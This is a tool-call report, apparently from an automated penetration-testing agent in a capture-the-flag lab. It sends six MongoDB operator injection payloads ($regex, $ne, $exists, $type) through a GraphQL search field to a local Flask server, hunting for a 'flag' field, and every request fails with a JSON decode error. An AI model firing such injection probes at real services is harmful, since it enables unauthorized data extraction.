# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4
- **Identifier**: batch_filter_oracle_probe
- **Call ID**: 3KvNC8watfYOKcmBPCTnaWXkyaa

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
https: auto
max-body-size: 4096
method: POST
packet: |-
    POST /api/users HTTP/1.1
    Host: 127.0.0.1:5003
    Content-Type: application/json
    Connection: close

    {"query":"query { users(search: \"{{PATH}}\", options: \"{\\\"skip\\\": 0, \\\"limit\\\": 10}\") { username email } }"}
paths: |-
    {\\"username\\":{\\"$regex\\":\\"^a\\"}}
    {\\"flag\\":{\\"$exists\\":true}}
    {\\"flag\\":{\\"$type\\":\\"string\\"}}
    {\\"flag.flag\\":{\\"$ne\\":null}}
    {\\"flag.value\\":{\\"$ne\\":null}}
    {\\"flag\\":{\\"$ne\\":\\"\\"}}
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 6
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/6] {\\"username\\":{\\"$regex\\":\\"^a\\"}} -> Status: 400, Size: 180 bytes
[info] [5/6] {\\"flag.value\\":{\\"$ne\\":null}} -> Status: 400, Size: 180 bytes
[info] [2/6] {\\"flag\\":{\\"$exists\\":true}} -> Status: 400, Size: 180 bytes
[info] [4/6] {\\"flag.flag\\":{\\"$ne\\":null}} -> Status: 400, Size: 180 bytes
[info] [3/6] {\\"flag\\":{\\"$type\\":\\"string\\"}} -> Status: 400, Size: 180 bytes
[info] [6/6] {\\"flag\\":{\\"$ne\\":\\"\\"}} -> Status: 400, Size: 180 bytes
[info] === Batch Request Summary ===
[info] Total: 6, Success: 6, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3014002467.txt
[info] === Batch HTTP Request Results ===
Total Requests: 6
Successful: 6
Filtered: 0
Errors: 0

--- Request #1 ---
Path: {\\"username\\":{\\"$regex\\":\\"^a\\"}}
Status: 400
Size: 180 bytes
HTTPS: false
Response:
HTTP/1.1 400 BAD REQUEST
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Tue, 15 Dec 2026 18:19:11 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 180

<!doctype html>
<html lang=en>
<title>400 Bad Request</title>
<h1>Bad Request</h1>
<p>Failed to decode JSON object: Expecting &#39;,&#39; delimiter: line 1 column 39 (char 38)</p>


--- Request #5 ---
Path: {\\"flag.value\\":{\\"$ne\\":null}}
Status: 400
Size: 180 bytes
HTTPS: false
Response:
HTTP/1.1 400 BAD REQUEST
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Tue, 15 Dec 2026 18:19:11 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 180

<!doctype html>
<html lang=en>
<title>400 Bad Request</title>
<h1>Bad Request</h1>
<p>Failed to decode JSON object: Expecting &#39;,&#39; delimiter: line 1 column 39 (char 38)</p>


--- Request #2 ---
Path: {\\"flag\\":{\\"$exists\\":true}}
Status: 400
Size: 180 bytes
HTTPS: false
Response:
HTTP/1.1 400 BAD REQUEST
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Tue, 15 Dec 2026 18:19:11 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 180

<!doctype html>
<html lang=en>
<title>400 Bad Request</title>
<h1>Bad Request</h1>
<p>Failed to decode JSON object: Expecting &#39;,&#39; delimiter: line 1 column 39 (char 38)</p>


--- Request #4 ---
Path: {\\"flag.flag\\":{\\"$ne\\":null}}
Status: 400
Size: 180 bytes
HTTPS: false
Response:
HTTP/1.1 400 BAD REQUEST
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Tue, 15 Dec 2026 18:19:11 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 180

<!doctype html>
<html lang=en>
<title>400 Bad Request</title>
<h1>Bad Request</h1>
<p>Failed to decode JSON object: Expecting &#39;,&#39; delimiter: line 1 column 39 (char 38)</p>


--- Request #3 ---
Path: {\\"flag\\":{\\"$type\\":\\"string\\"}}
Status: 400
Size: 180 bytes
HTTPS: false
Response:
HTTP/1.1 400 BAD REQUEST
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Tue, 15 Dec 2026 18:19:11 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 180

<!doctype html>
<html lang=en>
<title>400 Bad Request</title>
<h1>Bad Request</h1>
<p>Failed to decode JSON object: Expecting &#39;,&#39; delimiter: line 1 column 39 (char 38)</p>


--- Request #6 ---
Path: {\\"flag\\":{\\"$ne\\":\\"\\"}}
Status: 400
Size: 180 bytes
HTTPS: false
Response:
HTTP/1.1 400 BAD REQUEST
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Tue, 15 Dec 2026 18:19:12 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 180

<!doctype html>
<html lang=en>
<title>400 Bad Request</title>
<h1>Bad Request</h1>
<p>Failed to decode JSON object: Expecting &#39;,&#39; delimiter: line 1 column 39 (char 38)</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      {\\"username\\":{\\"$regex\\":\\"^a\\"}}           400      180       
[info] 5      {\\"flag.value\\":{\\"$ne\\":null}}                400      180       
[info] 2      {\\"flag\\":{\\"$exists\\":true}}                  400      180       
[info] 4      {\\"flag.flag\\":{\\"$ne\\":null}}                 400      180       
[info] 3      {\\"flag\\":{\\"$type\\":\\"string\\"}}            400      180       
[info] 6      {\\"flag\\":{\\"$ne\\":\\"\\"}}                    400      180       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
